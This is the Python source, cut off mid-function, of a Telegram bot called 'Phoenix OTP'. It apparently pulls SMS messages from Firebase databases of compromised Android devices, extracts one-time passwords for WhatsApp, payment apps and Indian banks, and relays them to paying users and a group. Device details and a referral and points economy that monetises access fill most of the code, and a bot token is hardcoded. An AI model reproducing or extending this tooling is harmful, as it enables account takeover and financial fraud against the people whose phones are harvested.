#!/usr/bin/env python3
"""
⏤͟͟͞͞𝐏ʜᴏᴇɴɪx 乂 𝐎𝐓𝐏 𓃭 — Complete Updated Edition
Owner: ⏤𝐊ᴀʀᴍᴀ 乂 Ｙᴀᴍɪ 乂👾 (@KARMAXYAMI78)
Bot: @GOJO_PHOENIX_bot
"""

import os
import re
import json
import time
import asyncio
import logging
import gc
import random
from html import escape as html_escape
from collections import Counter
from datetime import datetime
from typing import Optional, Dict, List, Tuple, Set

import aiohttp
from telegram import (
    Bot,
    Update,
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardRemove,
)
from telegram.ext import (
    Application,
    CommandHandler,
    CallbackQueryHandler,
    MessageHandler,
    filters,
    ContextTypes,
)

# ============================================================
# BOT CONFIG & DETAILS (READY TO RUN)
# ============================================================
BOT_TOKEN = os.getenv("BOT_TOKEN", "9228990422:AAGOuDSHY6GZkw4L654HTFkuWvwD2QuuNsM")
BOT_NAME = "𝐆ᴏᴋᴏ 乂 𝐏ʜᴏᴇɴɪx 𓆲"
BOT_BUTTON_LABEL = "⏤͟͟͞͞𝐏ʜᴏᴇɴɪx 乂 𝐎𝐓𝐏 𓃭"
BOT_USERNAME = "@GOJO_PHOENIX_bot"
BOT_URL = f"https://t.me/{BOT_USERNAME.lstrip('@')}"

ADMIN_IDS: Set[int] = {9019859699, 9280389198, 8750956814}
OWNER_NAME = "⏤𝐊ᴀʀᴍᴀ 乂 Ｙᴀᴍɪ 乂👾"
OWNER_USERNAME = "KARMAXYAMI78"
OWNER_URL = "https://t.me/KARMAXYAMI78"
ADMIN_ID = 9019859699
ADMIN_NAME = "⏤͟͟͞͞𝐊ᴀʀᴍᴀ 乂 Ｙᴀᴍɪ 乂𓅂"
ADMIN_USERNAME = "KARMAXYAMI78"
UPI_ID = "ahmadnizad@ptyes"

DISCUSS_GC_USERNAME = "@BOTYSAKUNAGC1"
DISCUSS_GC_ID = -1004399157520
DISCUSS_GC_URL = "https://t.me/BOTYSAKUNAGC1"

OTP_GROUP_USERNAME = "@BOTYSAKUNAGC1"
OTP_GROUP_URL = "https://t.me/BOTYSAKUNAGC1"

UPDATE_CHANNEL_USERNAME = "@SUKUNA_P4NEL_FREE"
UPDATE_CHANNEL_URL = "https://t.me/SUKUNA_P4NEL_FREE"

DEFAULT_MAINT_MSG = "📴 <b>Bᴏᴛ ɪꜱ ᴜɴᴅᴇʀ ᴍᴀɪɴᴛᴇɴᴀɴᴄᴇ. Pʟᴇᴀꜱᴇ ᴛʀʏ ʟᴀᴛᴇʀ.</b>"

DEFAULT_TG_CUSTOM_EMOJIS = {
    "✅": "6267008582294705964",
    "✔️": "6267225207560214192",
    "🔥": "6264785189394717307",
    "👑": "6266995104687330978",
    "💎": "6264791387032523779",
    "💰": "6267068789146260253",
    "📱": "6282996898701775483",
    "📲": "6282996898701775483",
    "☎️": "6282996898701775483",
    "📞": "6282996898701775483",
    "🔔": "6282619933717172908",
    "🎁": "6269214795325510848",
    "🎟": "5447183459602669338",
    "🎫": "5447183459602669338",
    "🎉": "6267117038808870117",
    "🚀": "5445284980978621387",
    "⚡": "6267107057304868214",
    "⚡️": "6267107057304868214",
    "🟢": "6266787022111773140",
    "🔑": "5447207511423719168",
    "🔒": "6282846669335702032",
    "🔐": "6282846669335702032",
    "🌐": "6285048454255220485",
    "💬": "6266794310671275367",
    "⏳": "6267229004311303657",
    "⏱️": "6285240160120477644",
    "🕒": "6285240160120477644",
    "👥": "6264720734820505831",
    "🏆": "6266973397922616654",
    "📊": "6266851803103499415",
    "📢": "6267129592998270736",
    "📣": "6267129592998270736",
    "🚨": "6267144651153609853",
    "⚠️": "6267039884016358504",
    "🚫": "6264989883241076562",
    "🛡": "5449683594425410231",
    "🤖": "6266786163118314630",
    "➡️": "6264699552041801361",
    "➤": "6264537399846507987",
    "👉": "6267119710278522544",
    "🔄": "6266866272848321043",
    "✨": "6285088169817805553",
    "📨": "6264777724741556322",
    "🔎": "6264695922794435129",
    "🔍": "6264695922794435129",
    "📜": "6266947228686892459",
    "🎲": "6266905902511559661",
    "👤": "6267150926100829360",
    "🆔": "6267172559851099903",
    "🔋": "6285289874366928559",
    "📶": "6284971355297290197",
}

def pe(emoji: str) -> str:
    """Wrap emoji in Telegram HTML <tg-emoji> tag for TG Premium animation."""
    if not PREMIUM_EMOJI_ENABLED:
        return emoji
    eid = DEFAULT_TG_CUSTOM_EMOJIS.get(emoji)
    if not eid:
        return emoji
    return f'<tg-emoji emoji-id="{eid}">{emoji}</tg-emoji>'

logging.basicConfig(
    level=logging.INFO,
    format="%(asctime)s | %(levelname)s | %(name)s | %(message)s",
)
logger = logging.getLogger("PhoenixOTPBot")

# ============================================================
# RUNTIME CONSTANTS & FILES
# ============================================================
FB_REQUEST_TIMEOUT = 10
FB_RETRY_MAX = 1
FB_RETRY_BACKOFF = 1.2
FB_CLIENTS_MAX_BYTES = 50 * 1024 * 1024
FB_MESSAGES_LIMIT = 10
MAX_FIREBASES = 40
CLEANUP_INTERVAL = 60
SMS_MONITOR_INTERVAL = 1
SMS_MONITOR_DURATION = 300
SMS_MONITOR_IDLE_TIMEOUT = 600
ADMIN_PANEL_EDIT_INTERVAL = 5
WELCOME_IMAGE_URL = "https://i.ibb.co/CK3s8vzR/Gemini-Generated-Image-en17gcen17gcen17.png"
WELCOME_IMG_FILE = os.getenv("WELCOME_IMG_FILE", "welcome_banner.jpg")
NUMBER_IMG_FILE = os.getenv("NUMBER_IMG_FILE", "number_banner.jpg")

FORCE_JOIN_FILE = os.getenv("FORCE_JOIN_FILE", "force_join_channels.json")
USER_IDS_FILE = os.getenv("USER_IDS_FILE", "bot_users.json")
MAINTENANCE_FILE = os.getenv("MAINTENANCE_FILE", "maintenance_mode.json")
GLOBAL_FB_FILE = os.getenv("GLOBAL_FB_FILE", "global_firebases.json")
PRIVATE_DB_FILE = os.getenv("PRIVATE_DB_FILE", "private_db_requests.json")
GLOBAL_DEVICE_CACHE_FILE = os.getenv("GLOBAL_DEVICE_CACHE_FILE", "global_devices_cache.json")
CAPTCHA_STATE_FILE = os.getenv("CAPTCHA_STATE_FILE", "captcha_state.json")
REFERRAL_DB_FILE = os.getenv("REFERRAL_DB_FILE", "referrals.json")
GIFT_CODES_FILE = os.getenv("GIFT_CODES_FILE", "gift_codes.json")
IMG_SETTINGS_FILE = os.getenv("IMG_SETTINGS_FILE", "img_settings.json")
CUSTOM_PLANS_FILE = os.getenv("CUSTOM_PLANS_FILE", "custom_plans.json")

ACCESS_CHECK_INTERVAL = 30
ADMIN_DEVICE_REFRESH_INTERVAL = 180
START_MONOTONIC = time.monotonic()

# Updated Economics per user request
REFERRAL_MINUTES = 10
REFERRAL_SECONDS = REFERRAL_MINUTES * 60
REFERRAL_POINTS = 6
FIRST_OTP_COST = 2  # 2 Points per 1 Number
TOTAL_OTPS_SENT = 0
PREMIUM_EMOJI_ENABLED = True

DEFAULT_CHANNELS = [
    {"id": UPDATE_CHANNEL_USERNAME, "label": UPDATE_CHANNEL_USERNAME, "url": UPDATE_CHANNEL_URL},
    {"id": DISCUSS_GC_USERNAME, "label": DISCUSS_GC_USERNAME, "url": DISCUSS_GC_URL},
]


# ============================================================
# FILE LOAD / SAVE HELPERS
# ============================================================
def _load_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, list):
            return [item for item in saved if isinstance(item, dict) and item.get("id")]
    except Exception:
        pass
    return list(DEFAULT_CHANNELS)


def _save_required_channels():
    try:
        with open(FORCE_JOIN_FILE, "w", encoding="utf-8") as fh:
            json.dump(REQUIRED_CHANNELS, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save force-join channels: %s", exc)


_save_channels = _save_required_channels


def _load_user_ids() -> Set[int]:
    try:
        with open(USER_IDS_FILE, "r", encoding="utf-8") as fh:
            values = json.load(fh)
        return {int(v) for v in values}
    except Exception:
        return set()


def _save_user_ids():
    try:
        with open(USER_IDS_FILE, "w", encoding="utf-8") as fh:
            json.dump(sorted(known_users), fh)
    except OSError as exc:
        logger.warning("could not save user ids: %s", exc)


_save_users = _save_user_ids


def _load_maintenance_state() -> Tuple[bool, str]:
    try:
        with open(MAINTENANCE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if isinstance(saved, dict):
            return bool(saved.get("enabled", False)), str(saved.get("msg") or DEFAULT_MAINT_MSG)
        return bool(saved), DEFAULT_MAINT_MSG
    except Exception:
        return False, DEFAULT_MAINT_MSG


def _save_maintenance_mode():
    try:
        with open(MAINTENANCE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": maintenance_mode, "msg": MAINT_MSG}, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save maintenance mode: %s", exc)


def _load_captcha_enabled() -> bool:
    try:
        with open(CAPTCHA_STATE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        return bool(saved.get("enabled", True)) if isinstance(saved, dict) else True
    except Exception:
        return True


def _save_captcha_enabled():
    try:
        with open(CAPTCHA_STATE_FILE, "w", encoding="utf-8") as fh:
            json.dump({"enabled": captcha_enabled}, fh)
    except OSError as exc:
        logger.warning("could not save captcha state: %s", exc)


def _load_global_firebases():
    try:
        with open(GLOBAL_FB_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, list):
            return []
        out = []
        for i, item in enumerate(saved):
            if isinstance(item, dict) and item.get("url"):
                u = str(item["url"]).strip().rstrip("/")
                while u.endswith(".json"):
                    u = u[:-5].rstrip("/")
                if "firebaseio.com" in u or "firebasedatabase.app" in u:
                    tag = str(item.get("tag") or f"FB{i + 1}")
                    out.append((u, tag))
        return out
    except Exception:
        return []


def _save_global_firebases():
    try:
        payload = [{"url": url, "tag": tag} for url, tag in global_fb_list]
        with open(GLOBAL_FB_FILE, "w", encoding="utf-8") as fh:
            json.dump(payload, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save global firebases: %s", exc)


def _retag_global_firebases():
    global global_fb_list
    global_fb_list = [(url, f"FB{i + 1}") for i, (url, _) in enumerate(global_fb_list)]


def _load_json_dict(path: str) -> dict:
    try:
        with open(path, "r", encoding="utf-8") as fh:
            d = json.load(fh)
        return d if isinstance(d, dict) else {}
    except Exception:
        return {}


def _save_json_dict(path: str, data: dict):
    try:
        with open(path, "w", encoding="utf-8") as fh:
            json.dump(data, fh, ensure_ascii=False, indent=2)
    except OSError as exc:
        logger.warning("could not save %s: %s", path, exc)


# ============================================================
# GLOBAL STATE
# ============================================================
REQUIRED_CHANNELS = _load_required_channels()
maintenance_mode, MAINT_MSG = _load_maintenance_state()
captcha_enabled = _load_captcha_enabled()
global_fb_list = _load_global_firebases()
_last_refresh_time: float = time.monotonic()

known_users: Set[int] = _load_user_ids()
banned_users: Set[int] = set()
user_access_state: Dict[int, bool] = {}
ADMIN_PANEL_LOGS: List[str] = []

GIFT_CODES_DB: Dict[str, dict] = _load_json_dict(GIFT_CODES_FILE)
PRIVATE_DB_DATA: Dict[str, dict] = _load_json_dict(PRIVATE_DB_FILE) or {
    "pending": {},
    "approved": {},
    "history": [],
}
PRIVATE_DB_DATA.setdefault("pending", {})
PRIVATE_DB_DATA.setdefault("approved", {})
PRIVATE_DB_DATA.setdefault("history", [])

IMG_SETTINGS: Dict[str, bool] = _load_json_dict(IMG_SETTINGS_FILE) or {
    "welcome_enabled": True,
    "number_enabled": True,
}
CUSTOM_PLANS_DB: Dict[str, str] = _load_json_dict(CUSTOM_PLANS_FILE) or {
    "STARTER": "1h",
    "PRO": "24h",
    "VIP": "7d",
}


def _save_gift_codes():
    _save_json_dict(GIFT_CODES_FILE, GIFT_CODES_DB)


def _save_private_db():
    _save_json_dict(PRIVATE_DB_FILE, PRIVATE_DB_DATA)


def _save_img_settings():
    _save_json_dict(IMG_SETTINGS_FILE, IMG_SETTINGS)


def _save_custom_plans():
    _save_json_dict(CUSTOM_PLANS_FILE, CUSTOM_PLANS_DB)


def _log_admin_act(tag: str, detail: str):
    ts = datetime.now().strftime("%d-%m %H:%M")
    ADMIN_PANEL_LOGS.append(f"[{ts}] {tag}: {detail}")
    if len(ADMIN_PANEL_LOGS) > 200:
        del ADMIN_PANEL_LOGS[: len(ADMIN_PANEL_LOGS) - 200]


# ---- Referral & Access DB ----
_referral_lock = asyncio.Lock()


def _load_referral_db() -> Dict[str, dict]:
    data = _load_json_dict(REFERRAL_DB_FILE)
    return data if isinstance(data, dict) else {}


def _save_referral_db():
    _save_json_dict(REFERRAL_DB_FILE, REFERRAL_DB)


def _save_referrals():
    _save_referral_db()


REFERRAL_DB: Dict[str, dict] = _load_referral_db()

_PHONE_PATTERNS = [
    re.compile(r"\b(?:\+91|91|0)?([6-9]\d{9})\b"),
    re.compile(r"\b(?:phone|mobile|number)[\s:]*([6-9]\d{9})\b", re.IGNORECASE),
    re.compile(r"[^0-9]([6-9]\d{9})[^0-9]"),
    re.compile(r"(\+91[-\s]?[6-9][0-9]{9})"),
    re.compile(r"(?:\b91)([6-9][0-9]{9})\b"),
    re.compile(r"(?:^|\s|:)([6-9][0-9]{9})(?:\s|$|\.)"),
]


# ============================================================
# UNICODE & FORMATTING HELPERS
# ============================================================
_SMALL_CAPS_MAP = str.maketrans(
    "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ",
    "ᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢᴀʙᴄᴅᴇꜰɢʜɪᴊᴋʟᴍɴᴏᴘǫʀꜱᴛᴜᴠᴡxʏᴢ",
)


def to_small_caps(text: str) -> str:
    return str(text).translate(_SMALL_CAPS_MAP)


def to_math_bold(text: str) -> str:
    out = []
    for char in str(text):
        code = ord(char)
        if "A" <= char <= "Z":
            out.append(chr(0x1D5D4 + (code - ord("A"))))
        elif "a" <= char <= "z":
            out.append(chr(0x1D5EE + (code - ord("a"))))
        elif "0" <= char <= "9":
            out.append(chr(0x1D7EC + (code - ord("0"))))
        else:
            out.append(char)
    return "".join(out)


def mask_phone_number(phone: str) -> str:
    digits = re.sub(r"\D", "", str(phone or ""))
    if len(digits) >= 10:
        d = digits[-10:]
        return f"{d[:4]}***{d[-3:]}"
    if len(digits) >= 6:
        return f"{digits[:2]}***{digits[-2:]}"
    return digits or "N/A"


def detect_service_name(sender: str, body: str) -> str:
    text = f"{sender} {body}".lower()
    known = [
        ("whatsapp", "WhatsApp"),
        ("telegram", "Telegram"),
        ("instagram", "Instagram"),
        ("facebook", "Facebook"),
        ("flipkart", "Flipkart"),
        ("amazon", "Amazon"),
        ("google", "Google"),
        ("paytm", "Paytm"),
        ("phonepe", "PhonePe"),
        ("gpay", "Google Pay"),
        ("uber", "Uber"),
        ("ola", "Ola"),
        ("swiggy", "Swiggy"),
        ("zomato", "Zomato"),
        ("snapchat", "Snapchat"),
        ("twitter", "Twitter/X"),
        ("microsoft", "Microsoft"),
        ("apple", "Apple"),
        ("binance", "Binance"),
        ("myntra", "Myntra"),
        ("meesho", "Meesho"),
        ("jio", "Jio"),
        ("airtel", "Airtel"),
        ("hdfc", "HDFC Bank"),
        ("sbi", "SBI"),
        ("icici", "ICICI"),
        ("axis", "Axis Bank"),
        ("kotak", "Kotak"),
    ]
    for key, label in known:
        if key in text:
            return label
    s = (sender or "").strip()
    if s and s.lower() != "unknown":
        return s[:20]
    return "SMS"


def format_user_profile_link(uid: int, username: str = "", first_name: str = "") -> str:
    uname = (username or "").strip().lstrip("@")
    if uname:
        label = html_escape(f"@{uname}")
        return f'<a href="https://t.me/{uname}">{label}</a>'
    display = html_escape((first_name or f"User_{uid}").strip())
    return f'<a href="tg://user?id={uid}">{display}</a>'


def format_last_5_sms_message(fb_tag: str, device_id: str, pairs: list, phone: str = "N/A") -> str:
    """Last 10 SMS History format (clean & spaced)."""
    lines = [
        "┌──────────────────────┐",
        f"  {pe('📨')} <b>𝐒ᴍs 𝐇ɪsᴛᴏʀʏ |</b>",
        "└──────────────────────┘",
        "",
        f"{pe('☎️')} <code>{html_escape(str(phone or 'N/A'))}</code>",
        f"{pe('📊')} <b>{len(pairs)} messages</b>",
        "",
    ]
    for idx, (k, m) in enumerate(pairs, start=1):
        when = _extract_msg_time(m, k)
        raw_body = _extract_msg_body(m) or "(empty)"
        body = html_escape(raw_body[:220])
        otp = _extract_otp(raw_body)
        otp_line = f"\n{pe('🔒')} <b>𝐎ᴛᴘ ➜</b> <code>{html_escape(otp)}</code>" if otp else ""
        lines.append(
            f"{pe('🟢')} <b>Msg #{idx} — {pe('⏱️')} {html_escape(when)}</b>\n"
            f"{pe('💬')} {body}{otp_line}\n"
        )
    return "\n".join(lines)[:3950]


def format_live_sms_alert(
    uid: int,
    username: str,
    first_name: str,
    service: str,
    device_id: str,
    phone: str,
    when: str,
    body: str,
    otp: Optional[str],
) -> str:
    """GROUP OTP Notification format."""
    user_link = format_user_profile_link(uid, username, first_name)
    masked = mask_phone_number(phone)
    otp_display = f"<code>{html_escape(otp)}</code>" if otp else "[]"
    safe_body = html_escape(body[:350] if body else f"{service} Notification")
    return (
        f"{pe('🔔')} 𝐍ᴇᴡ 𝐒ᴍs 𝐅ᴏᴜɴᴅ {pe('⚡')}\n\n"
        f"{pe('👤')} 𝐔sᴇʀ ➜ {user_link}\n"
        f"{pe('🌐')} 𝐒ᴇʀᴠɪᴄᴇ ➜ {html_escape(service)}\n\n"
        f"{pe('📱')} 𝐃ᴇᴠɪᴄᴇ 𝐈ᴅ ➜ <code>{html_escape(str(device_id))}</code>\n\n"
        f"{pe('☎️')} 𝐍ᴜᴍʙᴇʀ ➜ <code>{html_escape(masked)}</code>\n\n"
        f"{pe('⏱️')} 𝐓ɪᴍᴇ ➜ {html_escape(when)}\n\n"
        f"{pe('📨')} 𝐌ᴇssᴀɢᴇ ➜ {safe_body}\n\n"
        f"{pe('🔒')} 𝐎ᴛᴘ ➜ {otp_display}"
    )


def format_user_otp_alert(
    service: str,
    phone: str,
    when: str,
    body: str,
    otp: Optional[str],
) -> str:
    """Exact User OTP Alert format (no bold, clean style)."""
    masked = mask_phone_number(phone)
    otp_display = f'"{html_escape(otp)}"' if otp else '"XXXXXX"'
    safe_body = html_escape(body[:400] if body else "(no text)")
    return (
        f"╭━━━「 {pe('🔔')} 𝐍ᴇᴡ 𝐎ᴛᴘ 𝐀ʟᴇʀᴛ」━━━╮\n\n"
        f"{pe('🌐')} 𝐒ᴇʀᴠɪᴄᴇ ➜ {html_escape(service)}\n"
        f"{pe('☎️')} 𝐍ᴜᴍʙᴇʀ ➜ <code>{html_escape(masked)}</code>\n"
        f"{pe('⏱️')} 𝐓ɪᴍᴇ ➜ {html_escape(when)}\n\n"
        "━━━━━━━━━━━━━━━━━━\n\n"
        f"{pe('🔐')} 𝐎ᴛᴘ ➜ <code>{otp_display}</code>\n\n"
        "━━━━━━━━━━━━━━━━━━\n\n"
        f"{pe('📨')} 𝐌ᴇssᴀɢᴇ ➜ {safe_body}\n\n"
        "╰━━━━━━━━━━━━━━━━━━━━╯"
    )


def format_device_info_card(info: dict, uid: int, time_remaining_str: str = "05:00") -> str:
    """Device Info card: no bold, no Network line, Android=@OTP_GROUP, fixed Last Seen timestamp."""
    phone = str(info.get("phone") or "N/A")
    raw = info.get("raw") or {}
    battery = raw.get("battery") or raw.get("batteryLevel") or "-"
    if isinstance(battery, (int, float)):
        battery = f"{int(battery)}%"
    ip_addr = raw.get("ip") or raw.get("ipAddress") or "-"
    raw_last_seen = raw.get("lastSeen") or raw.get("last_seen") or raw.get("timestamp") or raw.get("updatedAt")
    if raw_last_seen:
        last_seen = _format_time(raw_last_seen)
    else:
        last_seen = datetime.now().strftime("%d-%m-%Y | %I:%M %p")
    fb_tag = str(info.get("fb_tag") or "FB1")
    dev_id = str(info.get("real_cid") or "-")
    access_str = format_remaining_time(uid)
    return (
        f"{pe('☎️')} 𝐍ᴜᴍʙᴇʀ ➜ <code>+91{html_escape(phone)}</code>\n"
        f"{pe('🔋')} 𝐁ᴀᴛᴛᴇʀʏ ➜ {html_escape(str(battery))}\n"
        f"{pe('🤖')} 𝐀ɴᴅʀᴏɪᴅ ➜ {OTP_GROUP_USERNAME}\n"
        f"{pe('🌐')} 𝐈ᴘ ➜ {html_escape(str(ip_addr))}\n"
        f"{pe('🕒')} 𝐋ᴀsᴛ 𝐒ᴇᴇɴ ➜ {html_escape(str(last_seen))}\n"
        f"{pe('🔥')} 𝐃ᴀᴛᴀʙᴀsᴇ ➜ <code>{html_escape(fb_tag)}</code>\n"
        f"{pe('🆔')} 𝐃ᴇᴠɪᴄᴇ 𝐈ᴅ ➜ <code>{html_escape(dev_id)}</code>\n"
        "━━━━━━━━━━━━━━━━━━━━\n"
        f"{pe('🔄')} 𝐓ɪᴍᴇ 𝐑ᴇᴍᴀɪɴɪɴɢ ➜ <code>{time_remaining_str}</code>\n"
        f"{pe('⏳')} 𝐀ᴄᴄᴇss ➜ {access_str}"
    )


# ============================================================
# ACCESS, POINTS & REFERRAL HELPERS
# ============================================================
def _ensure_user_record(user_id: int) -> dict:
    uid = str(user_id)
    if uid not in REFERRAL_DB:
        REFERRAL_DB[uid] = {
            "access_expires_at": 0.0,
            "referrals": [],
            "referred_by": None,
            "referral_count": 0,
            "points": 0,
            "history": [],
            "expired_notified": False,
            "cooldown_until": 0.0,
            "captcha_verified": False,
            "username": "",
            "first_name": "",
        }
    else:
        rec = REFERRAL_DB[uid]
        rec.setdefault("access_expires_at", 0.0)
        rec.setdefault("referrals", [])
        rec.setdefault("referred_by", None)
        rec.setdefault("referral_count", len(rec.get("referrals", [])))
        rec.setdefault("points", 0)
        rec.setdefault("history", [])
        rec.setdefault("expired_notified", False)
        rec.setdefault("cooldown_until", 0.0)
        rec.setdefault("captcha_verified", False)
        rec.setdefault("username", "")
        rec.setdefault("first_name", "")
    return REFERRAL_DB[uid]


def get_user_points(user_id: int) -> int:
    return int(_ensure_user_record(user_id).get("points", 0))


def add_user_points(user_id: int, delta: int):
    rec = _ensure_user_record(user_id)
    rec["points"] = max(0, int(rec.get("points", 0)) + int(delta))
    _save_referral_db()


def get_remaining_seconds(user_id: int) -> float:
    if user_id in ADMIN_IDS:
        return float("inf")
    rec = _ensure_user_record(user_id)
    return max(0.0, float(rec.get("access_expires_at", 0.0)) - time.time())


def has_access(user_id: int) -> bool:
    if user_id in ADMIN_IDS:
        return True
    return get_remaining_seconds(user_id) > 0 or get_user_points(user_id) >= FIRST_OTP_COST


def format_remaining_time(user_id: int) -> str:
    if user_id in ADMIN_IDS:
        return "🔏 𝐔ɴʟɪᴍɪᴛᴇᴅ ♾️"
    remaining = get_remaining_seconds(user_id)
    if remaining <= 0:
        return "Expired"
    total_seconds = int(remaining)
    if total_seconds < 60:
        return f"{total_seconds}s"
    total_minutes = total_seconds // 60
    hours = total_minutes // 60
    minutes = total_minutes % 60
    if hours > 0 and minutes > 0:
        return f"{hours}h {minutes}m"
    if hours > 0:
        return f"{hours}h"
    return f"{minutes}m"


def grant_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id)
    now = time.time()
    current = float(rec.get("access_expires_at", 0.0))
    base = current if current > now else now
    rec["access_expires_at"] = max(0.0, base + seconds)
    rec["expired_notified"] = False
    _save_referral_db()


def set_exact_access(user_id: int, seconds: int):
    rec = _ensure_user_record(user_id)
    if seconds <= 0:
        rec["access_expires_at"] = 0.0
    else:
        rec["access_expires_at"] = time.time() + seconds
    rec["expired_notified"] = False
    _save_referral_db()


def _update_user_access_time(user_id: int, op: str, seconds: int):
    if op == "=":
        set_exact_access(user_id, seconds)
    elif op == "-":
        grant_access(user_id, -abs(seconds))
    else:
        grant_access(user_id, abs(seconds))


def revoke_access(user_id: int):
    set_exact_access(user_id, 0)


def parse_duration_token(raw: str) -> Optional[Tuple[str, int, str]]:
    s = (raw or "").strip().lower()
    if not s:
        return None
    op = "+"
    if s.startswith("="):
        op = "="
        s = s[1:].strip()
    elif s.startswith("-"):
        op = "-"
        s = s[1:].strip()
    elif s.startswith("+"):
        op = "+"
        s = s[1:].strip()

    if s in ("0", "0m", "0s"):
        return ("=", 0, "0M")

    m = re.fullmatch(r"(\d+(?:\.\d+)?)(mo|s|m|h|d)", s)
    if not m:
        return None
    val = float(m.group(1))
    unit = m.group(2)
    mult = {"s": 1, "m": 60, "h": 3600, "d": 86400, "mo": 30 * 86400}[unit]
    secs = int(val * mult)
    lbl = f"{int(val) if val.is_integer() else val}{unit.upper()}"
    return (op, secs, lbl)


async def process_referral(referrer_id: int, referred_id: int, reward_type: str = "points") -> dict:
    async with _referral_lock:
        if referrer_id == referred_id:
            return {"success": False, "reason": "self_referral"}
        if referrer_id in ADMIN_IDS:
            return {"success": False, "reason": "admin_referrer"}
        if str(referrer_id) not in REFERRAL_DB:
            return {"success": False, "reason": "invalid_referrer"}
        ref_rec = _ensure_user_record(referrer_id)
        new_rec = _ensure_user_record(referred_id)
        if new_rec.get("referred_by") is not None:
            return {"success": False, "reason": "already_referred"}
        if referred_id in ref_rec.get("referrals", []):
            return {"success": False, "reason": "duplicate"}

        if reward_type == "time":
            grant_access(referrer_id, REFERRAL_SECONDS)
            reward_label = f"+{REFERRAL_MINUTES}m Access"
        else:
            add_user_points(referrer_id, REFERRAL_POINTS)
            reward_label = f"+{REFERRAL_POINTS} Points"
        ref_rec.setdefault("referrals", []).append(referred_id)
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        new_rec["referred_by"] = referrer_id
        new_rec["referral_reward_type"] = reward_type
        _save_referral_db()
        return {
            "success": True,
            "reason": "ok",
            "reward_label": reward_label,
            "referrer_remaining": format_remaining_time(referrer_id),
        }


async def check_referred_user_left(referred_id: int):
    try:
        uid = str(referred_id)
        if uid not in REFERRAL_DB:
            return None
        rec = REFERRAL_DB[uid]
        referrer_id = rec.get("referred_by")
        if not referrer_id:
            return None
        referrer_uid = str(referrer_id)
        if referrer_uid not in REFERRAL_DB:
            return None
        ref_rec = REFERRAL_DB[referrer_uid]
        if referred_id not in ref_rec.get("referrals", []):
            return None
        ref_rec["referrals"] = [r for r in ref_rec.get("referrals", []) if r != referred_id]
        ref_rec["referral_count"] = len(ref_rec["referrals"])
        # Revoke both the referral access time AND the referral points
        grant_access(referrer_id, -REFERRAL_SECONDS)
        add_user_points(referrer_id, -REFERRAL_POINTS)
        rec["referred_by"] = None
        _save_referral_db()
        return referrer_id
    except Exception as exc:
        logger.error("[REFERRAL] check_referred_user_left error: %s", exc)
        return None


# ============================================================
# FIREBASE HELPERS
# ============================================================
def normalize_fb_url(url: str) -> Optional[str]:
    try:
        if not url or not isinstance(url, str):
            return None
        u = url.strip()
        if not u.startswith("http"):
            return None
        if "firebaseio.com" not in u and "firebasedatabase.app" not in u:
            return None
        u = u.rstrip("/")
        while u.endswith(".json"):
            u = u[:-5].rstrip("/")
        return u
    except Exception:
        return None


def _load_global_device_cache():
    try:
        with open(GLOBAL_DEVICE_CACHE_FILE, "r", encoding="utf-8") as fh:
            saved = json.load(fh)
        if not isinstance(saved, dict) or not isinstance(saved.get("devices"), dict):
            return {"devices": {}, "online_count": 0, "offline_count": 0,
                    "per_fb": {}, "updated_at": ""}
        if "per_fb" not in saved:
            saved["per_fb"] = {}
        return saved
    except Exception:
        return {"devices": {}, "online_count": 0, "offline_count": 0,
                "per_fb": {}, "updated_at": ""}


def _save_global_device_cache(cache):
    try:
        tmp = f"{GLOBAL_DEVICE_CACHE_FILE}.tmp"
        with open(tmp, "w", encoding="utf-8") as fh:
            json.dump(cache, fh, ensure_ascii=False)
        os.replace(tmp, GLOBAL_DEVICE_CACHE_FILE)
    except OSError as exc:
        logger.warning("could not save device cache: %s", exc)


global_device_cache = _load_global_device_cache()


def build_fb_endpoint(base_url: str, path: str = "", query: str = "") -> str:
    base = base_url.rstrip("/")
    p = (path or "").strip("/")
    q = (query or "").strip().lstrip("?")
    url = f"{base}/{p}/.json" if p else f"{base}/.json"
    if q:
        url += f"?{q}"
    return url


async def fb_get_json(session, url, *, timeout=FB_REQUEST_TIMEOUT,
                      max_bytes=FB_CLIENTS_MAX_BYTES, retries=FB_RETRY_MAX):
    last_err = ""
    for attempt in range(retries + 1):
        try:
            async with session.get(url, timeout=aiohttp.ClientTimeout(total=timeout)) as resp:
                status = resp.status
                if status == 413:
                    return None, "TOO_LARGE", "HTTP 413"
                cl = resp.headers.get("Content-Length")
                if cl and cl.isdigit() and int(cl) > max_bytes:
                    return None, "TOO_LARGE", f"CL {cl}"
                body = b""
                async for chunk in resp.content.iter_chunked(8192):
                    body += chunk
                    if len(body) > max_bytes:
                        return None, "TOO_LARGE", "too big"
                text = body.decode("utf-8", errors="ignore").strip()
                if status in (401, 403):
                    return None, "ACCESS_DENIED", f"HTTP {status}"
                if status == 404:
                    return None, "NOT_FOUND", "HTTP 404"
                if status in (408, 504):
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "TIMEOUT", last_err
                if status == 429 or 500 <= status < 600:
                    last_err = f"HTTP {status}"
                    if attempt < retries:
                        await asyncio.sleep(FB_RETRY_BACKOFF ** attempt)
                        continue
                    return None, "HTTP_ERROR", last_err
                if status >= 400:
                    return None, "HTTP_ERROR", f"HTTP {status}"
                if not text or text == "null":
                    return None, "EMPTY_DATA", "null/empty"
                try:
                    data = json.loads(text)
                except json.JSONDecodeError:
                    return None, "INVALID_JSON", "json decode"
                if data is None:
                    return None, "EMPTY_DATA", "null"
                return data, "SUCCESS", ""
        except asyncio.TimeoutError:
            last_err = "timeout"
            if attempt < retries:
